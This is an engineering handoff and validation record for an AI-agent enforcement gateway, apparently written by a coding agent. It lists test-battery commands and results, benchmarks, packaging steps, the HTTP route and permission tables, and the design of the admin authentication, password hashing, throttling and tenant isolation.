- **TypeScript:** an implicitly typed `servers` array and an unreachable `??` in the chaos worker; fixed.
- **A probe script** run against the copy without `node_modules` failed: the KDF worker could not load and authentication failed closed (correct fail-closed behavior, my setup error).
- **B14 survived** the first mutation run (4-D.5): a gap in the mutant's target list and in the new failure tests, closed as described.
- **The final battery found no failure**, no flaky run and no stray process (`stray.log`). Before-fix evidence: the four new test files were run against the untouched Batch 3 source (`before/` in the evidence archive): **15 tests fail** — every test tagged with a defect id (F1 ×2, F2, F3, F4 ×2 plus the two SUCCEEDED-confirmation tests, F5 ×2, F6 ×2) and the untagged numeric-edge test (F6); every other new test passes on Batch 3, and `concurrency.test.ts` passes 4/4 on Batch 3 (no concurrency defect was found).

### 4-H Exact commands, environment and results (staging battery)
Environment: Node v22.23.4, npm 10.9.9, TypeScript 5.9.3, SQLite 3.53.4 (`node:sqlite`, experimental), linux/x64 kernel 6.18.44, 2 vCPU Intel Xeon @ 2.10 GHz, cloud VM, databases in `/tmp`. The battery script is `/home/claude/b4/final.sh` (copied into the evidence archive as `final.sh`): it runs on a clean extraction of the staging ZIP after `npm ci`, with `AIF_ANCHOR_DIR=$(mktemp -d)`.

| Command | Result |
|---|---|
| `npx tsc --noEmit` | exit 0 |
| `npm test` ×3 | 316/316, 316/316, 316/316 |
| `npm run test:sqlite` ×2 | 67/67, 67/67 |
| `sha256sum -c` Batch 3 list (45 files) | 45/45 OK |
| `sha256sum -c` Batch 4 new files (6) | 6/6 OK |
| migration checksums 1-5 | identical to section 16 (1 `9e7cfa21…`, 2 `29c81fde…`, 3 `62e9741a…`, 4 `5807ded0…`, 5 `117bbf17…`) |
| `node repro/batch1-repro.ts .` (memory; and SQLite via `--import ./test/support/sqlite-default.ts`) | 0 of 6, 0 of 6 |
| `node --no-warnings repro/batch2_1-repro.ts .` | 0 of 6 |
| `node --no-warnings repro/d5-repro.ts . 8 20 db` | 0/20 rounds, 0/160 opens failed |
| `test/security/concurrency.test.ts` ×3 | 4/4 each |
| `test/security/failure.test.ts` ×3 | 15/15 each |
| `test/security/authz.test.ts` ×2 | 12/12 each |
| `test/security/input-ai.test.ts` ×3 | 15/15 each |
| `test/http/multiprocess.test.ts` ×3, `restore` ×2, `execution` ×2 | 7/7, 3/3, 18/18 each |
| `test/sqlite/multiprocess` ×3, `crash` ×3, `rollback-multiprocess` ×2, `persistence` ×2 | 10/10, 5/5, 5/5, 15/15 each |
| `python3 repro/mutation-check.py` | 10 caught, none survived |
| `python3 repro/mutation-check-sqlite.py` | 43 caught (incl. deterministic-only pass), none survived |
| `python3 repro/mutation-check-http.py` | 29 caught, none survived |
| `python3 repro/mutation-check-batch4.py` | 16 caught, none survived |
| benchmarks (`bench.ts`, `bench-http.ts`, `bench-sqlite.ts`, `bench-password.ts`) | all exit 0 (figures below) |
| stray worker processes after the battery | none |

**Benchmarks** (sandbox, 2 vCPU, cloud VM, database in `/tmp`, other tests NOT running concurrently; not a production claim): 
- in-process, memory (`bench/bench.ts`, 20,000 calls): authorize-only read p50 0.050 ms / p99 0.225 ms (13,965/s); full proxy path p50 0.082 ms / p99 0.249 ms (9,345/s);
- SQLite (`bench/bench-sqlite.ts`): file, `synchronous=FULL`, full-path refund p50 4.27 ms / p99 10.05 ms (219/s); `NORMAL` 3.67 / 16.94 ms (227/s); 4 processes on one file 181-184/s total;
- HTTP (`bench/bench-http.ts`, keep-alive, loopback): memory submit refund p50 0.65 / p99 3.92 ms (1,301/s); SQLite submit refund p50 5.22 / p99 12.97 ms (169/s); 0 errors;
- Argon2id (`bench/bench-password.ts`, m=19456 KiB, t=2, p=1): verify p50 232 ms sequential; 4.2 verifications/s under concurrency; event-loop max lag 5.4 ms with the worker pool (55.8 ms on the main thread).
Comparable to the Batch 3 figures (3-K): e.g. SQLite HTTP refund p50 5.22 ms vs 4.84 ms, memory HTTP refund p50 0.65 vs 0.64 ms, Argon2id verify p50 232 vs 256 ms. The differences are within the run-to-run noise seen on this shared VM; the cost of the Batch 4 changes was not isolated separately.

**Staging vs final candidate.** The staging ZIP (`aif-batch4-staging.zip`, sha256 `3dc8394f940c7ce6291ad8247380d35897d7342bf8f8b92cfe621c1b25287166`) holds the final code and tests. The candidate `aif-enforcement-core-batch4-candidate.zip` differs from it only in `HANDOFF.md`, `README.md` and the added `BATCH4_SECURITY_VALIDATION_REPORT.md` (documentation filled with these results). Verified after building: the candidate was extracted into an empty directory, `npm ci`, then `tsc` exit 0, `npm test` 316/316, `npm run test:sqlite` 67/67, 51/51 test-file checksums OK, and a recursive diff against the extracted staging ZIP shows exactly these three documentation files differing (logs `fresh/` in the evidence archive).

### 4-I Batch 5 instructions: packaging and verification (DONE in Batch 5, see 5-A..5-D; kept for the record)
1. Start from `aif-enforcement-core-batch4-candidate.zip` (sha256 in the Batch 4 delivery message and `SHA256SUMS-batch4.txt`). Keep `aif-enforcement-core-batch3.zip` (`afe45f4f…`) and every older archive unchanged. Extract into an empty directory; Node >= 22.18; `npm ci`; `export AIF_ANCHOR_DIR=$(mktemp -d)`.
2. Run, and expect exactly:
   - `npx tsc --noEmit` exit 0;
   - `npm test` 316/316 (run it 3 times; the multi-process tests are timing sensitive);
   - `npm run test:sqlite` 67/67;
   - `sha256sum -c` of the section-16 list (51 files: the 45 Batch 3 files plus the 6 Batch 4 files): all OK;
   - migration checksums 1-5 exactly as in section 16 (`node -e "import('./src/sqlite/migrations.ts').then(m=>m.MIGRATIONS.forEach(x=>console.log(x.id,m.checksum(x))))"`);
   - `node repro/batch1-repro.ts .` 0 of 6, also with `--import ./test/support/sqlite-default.ts`; `node --no-warnings repro/batch2_1-repro.ts .` 0 of 6; `node --no-warnings repro/d5-repro.ts . 8 20 db` 0 failed;
   - `python3 repro/mutation-check.py`, `mutation-check-sqlite.py`, `mutation-check-http.py`, `mutation-check-batch4.py`: none survived;
   - the four `test/security/*.test.ts` files 3 times each in isolation (`node --no-warnings --test <file>`).
3. If anything differs, stop and report it; do not edit code or tests to make a check pass.
4. Packaging: build the final `aif-enforcement-core-batch4.zip` from the verified candidate, changing only the documentation that records the Batch 5 results; extract the candidate and the final ZIP independently and compare (only those documentation files may differ); compute sha256s; build an evidence archive; deliver without touching earlier deliverables.
5. Not in Batch 5: new features, the dashboard, real integrations or MCP adapters, PostgreSQL, new migrations or dependencies, weakening any control, compliance or production-readiness claims.

### 4-J Completed vs outstanding
- **Completed in Batch 4:** the four test areas of the owner's prompt (4-D); defects F1-F6 fixed with regression tests and mutants (4-C); limitations documented and pinned (4-F); untested scenarios listed (4-E); verification on a clean extraction (4-H); this chapter; the completion report.
- **Outstanding (not started):** Batch 5 packaging and verification (4-I); MCP and every real adapter; DNS-pinning HTTP adapter; dashboard; PostgreSQL / multi-host; MFA/SSO; independent security review. Nothing here has been reviewed by an independent party; **no compliance, completeness of security or production readiness is claimed.**

---------------------------------------------------------------------------------------------------

## Batch 3 record (HTTP API and authentication). The Batch 2.1 closure, Batch 2.1 and Batch 2 chapters below still apply except where this chapter says otherwise.

**Scope delivered:** the HTTP API, administrator authentication, RBAC over HTTP, migration 5. **Not in this batch:** dashboard, real integrations, PostgreSQL or multi-host operation, in-process TLS. The verification report is `BATCH3_VERIFICATION_REPORT.md`.

### 3-A Migration 5 (owner-authorized 2026-11-06, with conditions; documented and tested BEFORE any API code)
**Why:** password login (Argon2id) needs a place for password hashes, and login throttling must be shared by every process and survive restarts. Migrations 1-4 have neither.

**Schema (`src/sqlite/migrations.ts`, checksum `117bbf17905b04bebf0bdcb51fb170fddd8b2531de99f116d0aaac8e622df472`):**
- `admin_credentials(user_id PK, org_id, password_hash, created_at, updated_at, disabled_at, disabled_by)`:
  - `password_hash` must be an Argon2id v=19 PHC string (`$argon2id$v=19$m=..,t=..,p=..$salt$hash`, 60-256 chars): the database itself refuses plaintext, bcrypt, scrypt, argon2i or argon2id v=16 strings;
  - composite foreign key `(user_id, org_id) -> users(id, org_id)`: a credential belongs to a user of its own organization;
  - identity (`user_id`, `org_id`, `created_at`) immutable; disabling is permanent and records who did it; rows are never deleted (triggers).
- `auth_throttle(scope PK, window_start, attempts >= 0, updated_at)`: fixed-window attempt counters per scope (`acct:<org>:<user>`, `ip:<addr>`). Rows of expired windows may be deleted (pruning).
- Migrations 1-4: byte-identical (the diff of `migrations.ts` adds lines only; their four pinned checksums still match).

**Storage port:** `AuthPort` (`src/ports.ts`), `Backend.auth` (optional field so hand-built backends stay valid). `MemoryAuth` (`src/auth-store.ts`) and `SqliteAuth` (`src/sqlite/stores.ts`) apply the same rules (shared validators `checkPasswordHash`, `checkTokenRecord`; a differential test compares them).
- Token validity (unrevoked, unexpired, not idle) is a condition of the SQL query, never checked afterwards.
- `throttleTake(scopes)` charges one attempt to every scope or to none, inside one `BEGIN IMMEDIATE` transaction: concurrent attempts in any process cannot overshoot the limit (tested: 8 processes x 10 attempts, limit 5, exactly 5 granted, 3 rounds; a non-atomic version granted 14).

**Restore lockdown extended (`postRestoreLockdown`):** an older backup has forgotten every token revocation made after it was taken, so the lockdown now revokes EVERY admin token (`revoked_by = 'system:restore-lockdown'`; return value `adminTokensRevoked`). Not undone by the lockdown: password changes and credential disabling made after the backup (documented in the restore procedure).

**Tests:**
- Authorized changes, 12 assertion statements in 2 files (owner approvals of 2026-11-06; I first reported 8, then corrected to 12 before applying the last 3):
  - `test/sqlite/migrations.test.ts`: the id list `[1..5]`; migration 5's checksum pinned (the 4 earlier pins kept); upgrade `[2, 3, 4, 5]`; six-process `[1..5]`.
  - `test/sqlite/migration4.test.ts`: fresh install `[1..5]`; upgrade `[1..5]`; pending `[4, 5]` twice; restore `[1..5]`; generation `g0 + 2` twice (database and anchor; a Batch 2.1 upgrade now applies two migrations, each its own guarded transaction); six-process `'[1,2,3,4,5]'`. Test titles that say "migration 4" or "four migrations" were left as they were.
- New:
  - `test/sqlite/migration5.test.ts` (14 tests): fixture sanity; fresh-install constraints; real Batch 2.1-closed upgrade (every row byte-identical including `admin_tokens`, migrations 1-4 untouched, exactly one guarded write, security and financial state still enforced); 6-process concurrent upgrade x 3 rounds; tampering and downgrade refusal; pre-upgrade backup verify and CLI restore with token revocation; restore lockdown against a revoked-then-restored token; AuthPort semantics on both backends; durability across restart; the cross-process throttle race; the memory-vs-SQLite differential.
  - Supporting files: `test/sqlite/barrier.ts`, `test/workers/auth-worker.ts`, and the fixture `test/fixtures/batch2.1-closed-db/*`, written by the untouched closure code with `repro/make-batch2.1-closed-fixture.ts`.
- **Results at the migration-5 gate** (Node 22.23.4, before any API code): `tsc` exit 0; `npm test` 187/187; `test:sqlite` 67/67; checksums 25/27 unchanged, the 2 that differ being the authorized files. Final Batch 3 results: 3-J.

**Password hashing choice (owner: no preference):** `@noble/hashes` 2.4.0; design and evidence in 3-D.

### 3-B Implementation summary and files
**Design in one paragraph.**
- The HTTP layer authenticates the caller and validates the input. The engine authorizes.
- Admin routes declare an engine permission, checked with `Firewall.authorizeAdmin` (the engine's `guard`, which also audits a denial) before the body is read. The handler then calls a guarded `Firewall` method that checks again.
- Agent routes pass the agent key to the engine's agent-facing methods, which authenticate it themselves.
- The organization always comes from the credential.
- No route makes a security decision of its own; the route table is only a deny-by-default index into the engine.

**New files:**
- Server and authentication:
  - `src/http/server.ts` (422 lines: routes, pipeline, limits, headers, CORS, error mapping, graceful shutdown);
  - `src/http/validate.ts` (strict schemas, JSON limits); `src/http/ratelimit.ts` (token buckets); `src/http/index.ts` (entry point);
  - `src/auth/admin-auth.ts` (login, tokens, throttle use, password change, user administration, CLI provisioning);
  - `src/auth/password.ts` (Argon2id, worker pool, bounds); `src/auth/kdf-worker.ts`;
  - `src/auth-store.ts` (`MemoryAuth` + shared validators); `src/server-main.ts` (production server binary).
- Tests: `test/auth/password.test.ts`, `test/http/{auth,rbac,security,execution,loginload,multiprocess,restore,cli}.test.ts`, `test/http/{harness,mp}.ts`, `test/sqlite/migration5.test.ts`, `test/sqlite/barrier.ts`, `test/workers/{auth-worker,http-server-worker}.ts`, `test/fixtures/batch2.1-closed-db/*`.
- Tools: `bench/bench-http.ts`, `bench/bench-password.ts`, `repro/mutation-check-http.py`, `repro/make-batch2.1-closed-fixture.ts`, `package-lock.json` (pins `@noble/hashes` 2.4.0 by integrity hash).

**Modified (lines added / removed):**
- `src/gateway.ts` (+140/-5): additive methods for the API, with every existing method unchanged in behavior:
  - correlation id per request (`AsyncLocalStorage`); `authorizeAdmin`, `recordAuthEvent`, `restoreBlocked`;
  - agent-facing `agentIdentity`, `executeAs`, `tokenInfo`, `agentExecutionStatus`, `agentApprovalStatus`, `agentIngest`;
  - guarded `openSessionAs`, `ingestAs`, `listApprovals`, `getApproval`, `decideApprovalView`, `getExecution`, `exportAudit`, `currentPolicy`, `policyHistory`, `verifyPolicy`, `agentInfo`, `serviceStatus`, `healthy`;
  - `randomId('cor')` replaced by `cid()` (the request's id when set).
- `src/sqlite/stores.ts` (+74/-1, `SqliteAuth`); `src/ports.ts` (+37, `AuthPort`, optional `Backend.auth`); `src/sqlite/migrations.ts` (+29, migration 5); `src/sqlite/index.ts` (+10/-5: `auth` store, lockdown revokes admin tokens).
- `src/cli.ts` (+32/-3: provisioning); `src/backend.ts` (+4/-2); `src/types.ts` (+3/-1) and `src/registry.ts` (+2/-2): new permission `session:open`.
- `package.json` (one runtime dependency); `README.md`; `HANDOFF.md`.
- Tests: only the 12 authorized assertion statements (3-A).

All other files are byte-identical to the closed Batch 2.1 checkpoint.

### 3-C Route list (54 routes; generated from the route table, `test/http/rbac.test.ts` pins the 40 permission routes; rows 48-54 were added in Batch 7.3, see `dashboard/BATCH7_3_IMPLEMENTATION_REPORT.md`)
Roles: SA = SUPER_ADMIN, OA = ORG_ADMIN, SE = SECURITY_ENGINEER, AN = SECURITY_ANALYST, AP = APPROVER, AU = AUDITOR. "agent key" = `Authorization: Bearer aifk.<agent>.<secret>`; "admin token" = `Authorization: Bearer aift.<tok_id>.<secret>`. Path parameters have fixed formats (`agt_` + 12 hex, `apr_` + 16, `jti_` + 24, `ses_` + 16, `tok_` + 18, user ids `[A-Za-z0-9][A-Za-z0-9_.@-]{0,63}`); anything else is 400.

| # | Method & path | Credential | Engine permission | Roles allowed | Body (? = optional) / query |
|---|---|---|---|---|---|
| 1 | `GET /v1/health` | none | - | - | - |
| 2 | `POST /v1/auth/login` | none | - | - | orgId, userId, password |
| 3 | `GET /v1/auth/session` | admin token | none (self-service) | all | - |
| 4 | `POST /v1/auth/logout` | admin token | none (self-service) | all | - |
| 5 | `POST /v1/auth/password` | admin token | none (self-service) | all | currentPassword, newPassword |
| 6 | `GET /v1/auth/tokens` | admin token | none (self-service) | all | - |
| 7 | `POST /v1/auth/tokens/:tokenId/revoke` | admin token | none (self-service) | all | - |
| 8 | `GET /v1/status` | admin token | audit:read | SA OA SE AN AU | - |
| 9 | `POST /v1/admin/users` | admin token | org:manage | SA OA | userId, role, password |
| 10 | `POST /v1/admin/users/:userId/disable` | admin token | org:manage | SA OA | - |
| 11 | `POST /v1/admin/users/:userId/password` | admin token | org:manage | SA OA | password |
| 12 | `GET /v1/admin/users/:userId/tokens` | admin token | org:manage | SA OA | - |
| 13 | `POST /v1/tools` | admin token | integration:manage | SA OA SE | name, kind, adapter, sensitivity?, params, required?, amountField?, destinationField?, urlFields?, resourceField?, outputTrust?, requiresIdempotencyKey?, reversible?, countField? |
| 14 | `POST /v1/agents` | admin token | agent:manage | SA OA SE | name, grants, limits?, environment? |
| 15 | `GET /v1/agents/:agentId` | admin token | agent:suspend | SA OA SE AN | - |
| 16 | `POST /v1/agents/:agentId/suspend` | admin token | agent:suspend | SA OA SE AN | reason |
| 17 | `POST /v1/agents/:agentId/reinstate` | admin token | agent:manage | SA OA SE | - |
| 18 | `POST /v1/agents/:agentId/revoke` | admin token | agent:manage | SA OA SE | - |
| 19 | `POST /v1/agents/:agentId/rotate-key` | admin token | agent:manage | SA OA SE | - |
| 20 | `GET /v1/agents/:agentId/scorecard` | admin token | audit:read | SA OA SE AN AU | - |
| 21 | `POST /v1/sessions` | admin token | session:open | SA OA SE | agentId, instruction, scopeTools? |
| 22 | `POST /v1/sessions/:sessionId/content` | admin token | session:open | SA OA SE | source, trust, text |
| 23 | `GET /v1/sessions/:sessionId/provenance` | admin token | audit:read | SA OA SE AN AU | - |
| 24 | `POST /v1/policy/simulate` | admin token | simulate | SA OA SE AN | agentId, tool, args, tainted?, injectionSuspected?, alternateRules? |
| 25 | `GET /v1/policies/current` | admin token | policy:read | SA OA SE AN AP AU | - |
| 26 | `GET /v1/policies/history` | admin token | policy:read | SA OA SE AN AP AU | - |
| 27 | `GET /v1/policies/verify` | admin token | policy:read | SA OA SE AN AP AU | - |
| 28 | `POST /v1/policies` | admin token | policy:write | SA OA SE | rules, note |
| 29 | `PUT /v1/killswitch` | admin token | killswitch | SA OA SE | on |
| 30 | `GET /v1/approvals` | admin token | approval:decide | SA OA AP | - / query: status? |
| 31 | `GET /v1/approvals/:approvalId` | admin token | approval:decide | SA OA AP | - |
| 32 | `POST /v1/approvals/:approvalId/decision` | admin token | approval:decide | SA OA AP | decision, reason?, expectedBindingHash? (Batch 7.4) |
| 33 | `POST /v1/approvals/:approvalId/revoke` | admin token | approval:decide | SA OA AP | - |
| 34 | `GET /v1/executions` | admin token | execution:read | SA OA SE AN AU | - / query: state? |
| 35 | `GET /v1/executions/:executionId` | admin token | execution:read | SA OA SE AN AU | - |
| 36 | `POST /v1/executions/:executionId/resolve` | admin token | execution:resolve | SA OA SE | outcome, note |
| 37 | `GET /v1/audit` | admin token | audit:read | SA OA SE AN AU | - / query: type?, agentId?, tool?, decision?, from?, to?, correlationId?, limit? |
| 38 | `GET /v1/audit/verify` | admin token | audit:read | SA OA SE AN AU | - |
| 39 | `GET /v1/audit/export` | admin token | audit:read | SA OA SE AN AU | - |
| 40 | `GET /v1/incidents` | admin token | incident:read | SA OA SE AN AP AU | - |
| 41 | `POST /v1/agent/authorize` | agent key | - | - | sessionId, tool, args, idempotencyKey?, approvalId? |
| 42 | `POST /v1/agent/execute` | agent key | - | - | executionToken, args |
| 43 | `POST /v1/agent/submit` | agent key | - | - | sessionId, tool, args, idempotencyKey?, approvalId? |
| 44 | `GET /v1/agent/executions/:executionId` | agent key | - | - | - |
| 45 | `GET /v1/agent/executions` | agent key | - | - | - / query: idempotencyKey? |
| 46 | `GET /v1/agent/approvals/:approvalId` | agent key | - | - | - |
| 47 | `POST /v1/agent/sessions/:sessionId/content` | agent key | - | - | source, text |
| 48 | `GET /v1/monitor/agents` | admin token | agent:suspend | SA OA SE AN | - / query: status?, limit?, cursor? |
| 49 | `GET /v1/monitor/decisions` | admin token | audit:read | SA OA SE AN AU | - / query: from?, to?, bucket? |
| 50 | `GET /v1/monitor/finance` | admin token | execution:read | SA OA SE AN AU | - / query: days? |
| 51 | `GET /v1/monitor/approvals` | admin token | approval:decide | SA OA AP | - / query: status?, limit?, cursor? |
| 52 | `GET /v1/monitor/executions` | admin token | execution:read | SA OA SE AN AU | - / query: state?, agentId?, hasAmount?, limit?, cursor? |
| 53 | `GET /v1/monitor/incidents` | admin token | incident:read | SA OA SE AN AP AU | - / query: severity?, status?, agentId?, limit?, cursor? |
| 54 | `GET /v1/monitor/audit` | admin token | audit:read | SA OA SE AN AU | - / query: type?, agentId?, tool?, decision?, from?, to?, limit?, cursor?, approvalId? (Batch 7.4) |

**Request rules (all routes):**
- Bodies: `Content-Type: application/json` (415 otherwise); at most 64 KiB, enforced on the stream (413), UTF-8 only.
- JSON limits: depth at most 24, at most 20,000 nodes, strings at most 10,000 characters; no `__proto__`, `constructor` or `prototype` keys; no unknown fields at any level; no control characters in strings.
- A route without a body refuses a non-empty one.
- Query parameters: only those listed above; duplicates refused.
- URL at most 2048 (414); headers at most 16 KiB (431).
- An unknown route is 404; a wrong method is 405 with `Allow`.

**Response format:**
- `{"ok": bool, "data"|"error": {...}, "correlationId": "req_..."}`. The same id is in the `X-Correlation-Id` header and in every audit entry the request writes.
- Errors are `{code, message[, field]}`, with no stack traces, SQL, paths or internal ids. Internal failures are `500 INTERNAL`; database unavailable or not current is `503 UNAVAILABLE`.

**Engine outcomes** (authorize / execute / submit) return the full outcome in `data`, plus `executionToken`, `executionId` and `tokenExpiresAt` when authorized. Status codes:

| Status | When |
|---|---|
| 200 | AUTHORIZED or EXECUTED |
| 202 | PENDING_APPROVAL |
| 401 | UNAUTHENTICATED |
| 403 | other denials |
| 409 | replay, duplicate, in-flight, unresolved, or approval reused |
| 429 | rate limited or loop detected |
| 504 | FAILED_CLOSED with `executionState: UNKNOWN`: the operation may have happened; do not retry, query the status |
| 502 | definitive integration failure |
| 503 | restore recovery required |
| 500 | fail closed |

**Permission matrix** (`src/registry.ts`; Batch 3 added `session:open`):

| Permission | SA | OA | SE | AN | AP | AU |
|---|---|---|---|---|---|---|
| agent:manage | yes | yes | yes | - | - | - |
| agent:suspend | yes | yes | yes | yes | - | - |
| approval:decide | yes | yes | - | - | yes | - |
| audit:read | yes | yes | yes | yes | - | yes |
| execution:read | yes | yes | yes | yes | - | yes |
| execution:resolve | yes | yes | yes | - | - | - |
| incident:read | yes | yes | yes | yes | yes | yes |
| integration:manage | yes | yes | yes | - | - | - |
| killswitch | yes | yes | yes | - | - | - |
| org:manage | yes | yes | - | - | - | - |
| policy:read | yes | yes | yes | yes | yes | yes |
| policy:write | yes | yes | yes | - | - | - |
| session:open | yes | yes | yes | - | - | - |
| simulate | yes | yes | yes | yes | - | - |

Agents hold no role: an agent key reaches only the 7 agent routes, and an admin token reaches none of them (tested for every route).

### 3-D Authentication architecture, token and session lifecycle, password hashing
**Two credential classes, never interchangeable:**
- **Agent API keys:** existing, stored as SHA-256; rotated, suspended or revoked by administrators.
- **Administrator bearer tokens** (`admin_tokens`, migration 4).
- No cookies are used, so there is no ambient credential and CSRF does not apply (documented; a cookie-based dashboard in Batch 4 must add CSRF protection).

**Token:**
- Format `aift.tok_<18 hex>.<43 base64url>`; the secret is 32 bytes from `crypto.randomBytes`.
- Stored: `HMAC-SHA256(signing key, "aif-admin-token|v1|" + secret)` as 64 lowercase hex. The raw token is returned once and never stored, logged or audited (tested by scanning the database files, the audit export and the access log).
- Verification steps:
  1. Format check.
  2. SQL `WHERE id=? AND revoked_at IS NULL AND expires_at > now`, plus `COALESCE(last_used_at, created_at) > now - idle` for login sessions.
  3. Constant-time comparison of the HMAC.
  4. The user still exists in the token's org, and the org exists.
  5. The credential is not disabled.
  6. The database is provably current.

**Lifecycle:**
- **Login session:** label `session`, absolute TTL 8 h, idle timeout 30 min (`last_used_at` is written at most once per 60 s, so idle precision is ±60 s).
- **CLI API token:** label `api:<label>`, no idle timeout, maximum TTL 90 days.
- **Revocation ends a token permanently** (a schema trigger keeps it revoked). It happens on:
  - logout;
  - `POST /v1/auth/tokens/:id/revoke` (one's own token, or anyone's in the org with `org:manage`);
  - password change (all tokens of that user, including the current one);
  - admin password reset or user disable;
  - CLI `revoke-tokens`;
  - restore lockdown (every token).
- **Expiry and revocation are re-read from the database on every request,** so every process sees a revocation at once (tested across 3 processes).

**Login (`AdminAuth.login`):**
1. If the database is not provably current: `UNAVAILABLE` (503).
2. Charge one attempt, atomically and shared by every process (`auth_throttle`, in one `BEGIN IMMEDIATE` transaction), to `acct:<org>:<user>` (5 per 15 min) and `ip:<source>` (50 per 15 min). If either is exhausted: 429 with `Retry-After`, no Argon2 work.
3. Exactly one Argon2id derivation, whether the account exists or not:
   - existing account: the real verification;
   - unknown, disabled, wrong-org or passwordless account: a dummy hash of identical cost.
4. Failure: one uniform `401 INVALID_CREDENTIALS`. Status, body, headers and work were tested identical across 6 failure kinds.
5. Success, in one transaction: re-read the credential (a disable or password change that raced with the hash check wins), clear the account counter, give the source its attempt back, rehash if the parameters changed, issue the session, audit `auth.login.succeeded`.
6. `BUSY` (hashing capacity exhausted): both charged attempts are refunded and the answer is `503 BUSY` with `Retry-After: 1`, identical for every account.

**Password hashing (owner requirement 1):**
- **API, verified against the installed package** (`node_modules/@noble/hashes/argon2.d.ts`, version 2.4.0): `argon2idAsync(password, salt, { t, m, p, dkLen, version, maxmem, asyncTick })`.
- **Known-answer checks:**
  - it reproduces the RFC 9106 §5.3 Argon2id test vector (`0d640df5…6b01e659`), sync and async;
  - the worker pool reproduces a hash computed by the reference C implementation (`argon2` 0.44.0) at the production parameters (test).
- **Parameters (explicit, never library defaults):**
  - m = 19,456 KiB, t = 2, p = 1, version 0x13, 16-byte random salt, 32-byte output, standard PHC string;
  - `maxmem` = m x 1 KiB + 1 MiB (the library default is 1 GiB).
- **Reasoning for the parameters:**
  - this is the OWASP Password Storage Cheat Sheet minimum for Argon2id;
  - RFC 9106's stronger settings (e.g. 64 MiB / t=3) cost several seconds per login in pure JS on this hardware;
  - p > 1 buys nothing here because the JS implementation computes lanes sequentially;
  - anything below m = 19,456 or t = 2 is refused unless `allowWeakForTests` is set (test suites only, never by the server binary).
- **Execution model:**
  - `argon2idAsync` runs inside a pool of worker threads (default cores - 1, at least 1, at most 4). The server's event loop never runs Argon2.
  - Benchmarked: with 16 concurrent hashes the worker pool caused at most 30 ms of event-loop lag. Running `argon2idAsync` on the main thread caused 62 ms with only 4.
- **No fallback.** There is no bcrypt, scrypt, Argon2i or plaintext path. If the worker fails or times out, or the hasher is closed, the operation fails and login is refused (tested). The database CHECK constraint refuses anything but an argon2id v=19 PHC string (tested with plaintext, bcrypt, scrypt, argon2i and v=16).
- **Stored-hash bounds:** m ≤ 64 MiB, t ≤ 10, p ≤ 4, hash length 16-64. Anything outside is "no match" after a dummy derivation.
- **Password rules for new passwords:** 12-256 characters, at most 1024 UTF-8 bytes, must not contain the user id, not one repeated character. Entropy cannot be measured.
- **AUDIT TRANSPARENCY (owner requirement 4):** the Argon2 implementation in `@noble/hashes` is **NOT covered** by the package's Cure53 audit. Its README says: "audited ... at version 1.0.0, in Jan 2022 ... Scope: everything, besides `blake3`, `sha3-addons`, `sha1` and `argon2`, which have not been audited". Our own assurance is limited to the two known-answer tests above and the wider test suite. That is a functional check, not a security audit (no side-channel review, no memory-safety review beyond JS semantics).

### 3-E Resource-exhaustion protection (owner requirement 3)
All layers, in the order a login meets them:
1. Per-source request bucket (default 1200/min, per process).
2. Per-source login bucket (20/min, burst 10, per process): refused before any database or Argon2 work.
3. Failed-authentication bucket per source (30/min) for bearer failures.
4. The login concurrency gate: at most `threads + maxQueue` logins and password changes in flight per process, then `503 BUSY` before the throttle is charged.
5. The shared account/source throttle (step 2 of login, persistent).
6. The hasher's bounded queue (`maxQueue`, default 8: BUSY beyond), with a per-derivation deadline (10 s: the worker is terminated and replaced, and the login fails closed).

Tested (`test/http/loginload.test.ts`, production parameters, 2 vCPU):
- **90-request flood** (valid, wrong, unknown and cross-tenant at once):
  - statuses only 200/401/503; 81 uniform `503 BUSY`;
  - nobody wrongly authenticated, no cross-tenant success;
  - peak Argon2 concurrency 1 (= threads); Argon2 work ≤ requests;
  - health probe p50 1.5 ms, max 73 ms during the flood;
  - an untouched account logs in normally afterwards;
  - BUSY refusals were not charged to the attacked account.
- **24 simultaneous wrong passwords against one account:** exactly 5 verified (5 Argon2 derivations), 19 refused with 429. The right password is then refused too (locked), while another tenant and another account are unaffected.
- **Gate with 0 queue:** BUSY refusals never lock the legitimate user out.

### 3-F Tenant isolation
- Every admin request carries `(userId, orgId)` from its token. Every agent request carries the agent's `orgId` from its key.
- Engine methods take the org from that and look objects up org-scoped: approvals by `(org, id)`, executions checked `orgId`, agents through `ownedAgent`, sessions checked against the agent and org. Another tenant's id therefore looks like "not found" (404), never 403.
- Client-supplied tenant fields are rejected outright: unknown body fields and query parameters are 400.
- The storage layer enforces it too: composite foreign keys including `org_id` (migrations 1-5), credentials and tokens bound to `users(id, org_id)`, throttle scopes containing the org.
- Tested:
  - 13 org-A object operations attempted by an org-B administrator: all 404, nothing changed;
  - org-B listings contain no org-A data;
  - an org-B agent cannot see org-A executions, approvals or sessions;
  - a stolen execution token presented with another agent's key: `403 TOKEN_AGENT_MISMATCH`;
  - the same, across 3 processes;
  - under login load.

### 3-G Approvals and separation of duties
- Approvals bind org, agent, session, tool, exact arguments, policy version and expiry (Batch 1). Over HTTP:
  - `GET /v1/approvals` and `GET /v1/approvals/:id` show the exact operation and parameters, risk, reasons, impact and binding hash (the internal signature and dedupe key are not returned);
  - `POST .../decision` decides once (409 afterwards).
- **Separation of duties** (`applyDecision`, engine): the requester of an approval is the session's `userId`, which over HTTP is ALWAYS the authenticated administrator who opened the session (`openSessionAs`; it cannot be set by the client). That user gets `403 SEPARATION_OF_DUTIES` when approving their own request (tested with SUPER_ADMIN as requester).
- Refused: AUDITOR, SECURITY_ANALYST and SECURITY_ENGINEER (403, no `approval:decide`), another tenant's APPROVER (404), agents (401: no route).
- Changed parameters are `APPROVAL_MISMATCH`; reuse is `APPROVAL_REUSED`.
- Concurrent decisions across 3 processes produce exactly one decision; concurrent use produces exactly one payment at the provider.

### 3-H Security controls (implemented and tested) and what they do not cover
- **Headers on every response:**
  - `Cache-Control: no-store`, `Pragma: no-cache`, `X-Content-Type-Options: nosniff`, `X-Frame-Options: DENY`;
  - `Content-Security-Policy: default-src 'none'; frame-ancestors 'none'`, `Referrer-Policy: no-referrer`, `Cross-Origin-Resource-Policy` and `-Opener-Policy: same-origin`, `X-Correlation-Id`;
  - no `X-Powered-By` or `Server`;
  - HSTS only when `AIF_HSTS=1`.
- **CORS:** none by default. Only exact configured origins get `Access-Control-Allow-Origin`; credentials mode is never enabled; other preflights are 403.
- **Timeouts and connections:** headers 10 s, whole request 15 s (checked every 1 s), idle socket 120 s, keep-alive 5 s, 512 connections, 64 headers. Slow clients are cut off (tested).
